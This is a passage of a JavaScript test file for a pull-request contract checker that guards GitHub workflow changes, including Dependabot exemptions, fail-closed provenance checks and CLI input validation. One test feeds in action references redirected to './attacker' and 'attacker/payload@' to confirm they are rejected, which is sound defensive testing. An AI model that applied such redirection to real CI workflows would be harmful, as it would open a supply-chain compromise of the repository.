  test(`Dependabot workflow exemption rejects ${label} changes`, async () => {
    const errors = await dependabotErrors((state) => {
      const key = `${HEAD_SHA}:.github/workflows/example.yml`;
      const current = Buffer.from(state.contents.get(key).content, 'base64').toString('utf8');
      state.contents.set(key, encodedFile(mutateText(current), '5b'.repeat(20)));
    }, true);
    assert.match(errors.join(' '), /changes more than structured uses/);
  });
}

test('local action redirection is not a Dependabot action-reference update', () => {
  const before = `jobs:\n  x:\n    steps:\n      - uses: actions/checkout@${'a'.repeat(40)}\n`;
  assert.equal(workflowUsesOnlyDifference(before, before.replace(/actions\/checkout@\w+/, './attacker')), false);
  assert.equal(workflowUsesOnlyDifference(before, before.replace('actions/checkout@', 'attacker/payload@')), false);
});

test('Dependabot provenance API failure is fail closed', async () => {
  assert.match((await dependabotErrors((state) => { state.errors.graphql = 'forbidden'; })).join(' '), /Could not verify/);
});

test('Dependabot cannot target main', () => {
  assert.match(validatePullRequestContract(dependabotEvent(undefined, 'main')).errors.join(' '), /Pull requests to main must come from dev\./);
});

test('CLI rejects malformed JSON before any API operation', () => {
  const directory = fs.mkdtempSync(path.join(os.tmpdir(), 'brightpath-contract-'));
  const eventPath = path.join(directory, 'event.json');
  try {
    fs.writeFileSync(eventPath, '{', 'utf8');
    const result = spawnSync(process.execPath, ['scripts/check-pr-spec-contract.mjs', '--event', eventPath], { cwd: process.cwd(), encoding: 'utf8' });
    assert.equal(result.status, 1);
    assert.match(result.stderr, /cannot validate pull-request contract/);
  } finally { fs.rmSync(directory, { recursive: true, force: true }); }
});

test('CLI rejects absent API token and trust root', () => {
  const directory = fs.mkdtempSync(path.join(os.tmpdir(), 'brightpath-contract-'));
  const eventPath = path.join(directory, 'event.json');
  try {
    fs.writeFileSync(eventPath, JSON.stringify(event()), 'utf8');
    const result = spawnSync(process.execPath, ['scripts/check-pr-spec-contract.mjs', '--event', eventPath], {
      cwd: process.cwd(), encoding: 'utf8', env: { ...process.env, GITHUB_TOKEN: '', TRUST_ROOT_SHA: '' },
    });
    assert.equal(result.status, 1);
    assert.match(result.stderr, /GITHUB_TOKEN is required/);
  } finally { fs.rmSync(directory, { recursive: true, force: true }); }
});
